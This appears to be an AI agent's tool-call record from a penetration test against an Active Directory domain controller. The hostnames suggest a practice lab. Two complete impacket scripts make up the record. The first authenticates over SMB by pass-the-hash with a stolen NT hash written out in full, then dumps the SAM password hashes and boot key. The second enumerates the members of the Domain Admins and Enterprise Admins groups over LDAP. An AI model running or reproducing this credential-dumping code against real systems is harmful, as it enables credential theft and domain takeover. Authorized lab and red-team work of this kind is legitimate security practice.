# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sam_dump_attempt6","params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nimport traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.examples.secretsdump import RemoteOperations, SAMHashes\nIP=\"192.168.56.11\"; NT=\"831486ac7f26860c9e2f51ac91e1a07a\"\ns=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login(\"robb.stark\",\"\",\"NORTH\",\"\",unhexlify(NT))\nprint(\"[+] admin SMB session on WINTERFELL (robb.stark PtH)\", flush=True)\nro=RemoteOperations(s, False, IP)\ntry:\n    ro.enableRegistry()\n    bootKey=ro.getBootKey()\n    print(\"[+] bootKey:\", bootKey.hex(), flush=True)\n    sam=ro.saveSAM()\n    print(\"=== WINTERFELL SAM dump ===\", flush=True)\n    SAMHashes(sam, bootKey, perSecretCallback=lambda a: print(a, flush=True), isRemote=True).dump()\nexcept Exception:\n    traceback.print_exc()\nfinally:\n    try: ro.finish()\n    except Exception: pass\nPY","timeout":300},"reason":"attempt6 重跑 DC .11 SAM 导出，产出 Administrator:500 证据","tool_name":"bash"},{"identifier":"ldap_groups_attempt6","params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 120 python3 - \u003c\u003c'PY'\nfrom impacket.ldap import ldap as il\nbase=\"dc=north,dc=sevenkingdoms,dc=local\"\nc=il.LDAPConnection(\"ldap://192.168.56.11:389\", base, \"192.168.56.11\")\nc.login(\"robb.stark\",\"\",\"NORTH\",\"\",\"831486ac7f26860c9e2f51ac91e1a07a\")\ndef conv(a):\n    out={}\n    for it in a:\n        try: out[str(it[\"type\"])]=[str(x) for x in it[\"vals\"]] if it[\"vals\"] is not None else []\n        except Exception: pass\n    return out\nfor gname in [\"Domain Admins\",\"Enterprise Admins\"]:\n    r=c.search(searchBase=base, scope=2, searchFilter=\"(\u0026(objectClass=group)(cn=%s))\"%gname, attributes=[\"cn\",\"member\"], sizeLimit=0)\n    for it in r:\n        d=conv(it[\"attributes\"]); members=d.get(\"member\",[])\n        print(\"GROUP %s members=%d\" % (gname, len(members)), flush=True)\n        for m in members: print(\"   \", m, flush=True)\nc.close()\nPY","timeout":180},"reason":"attempt6 重跑 LDAP 特权组枚举，产出 Domain Admins 成员证据","tool_name":"bash"}],"identifier":"attempt6_sam_and_groups"}
```

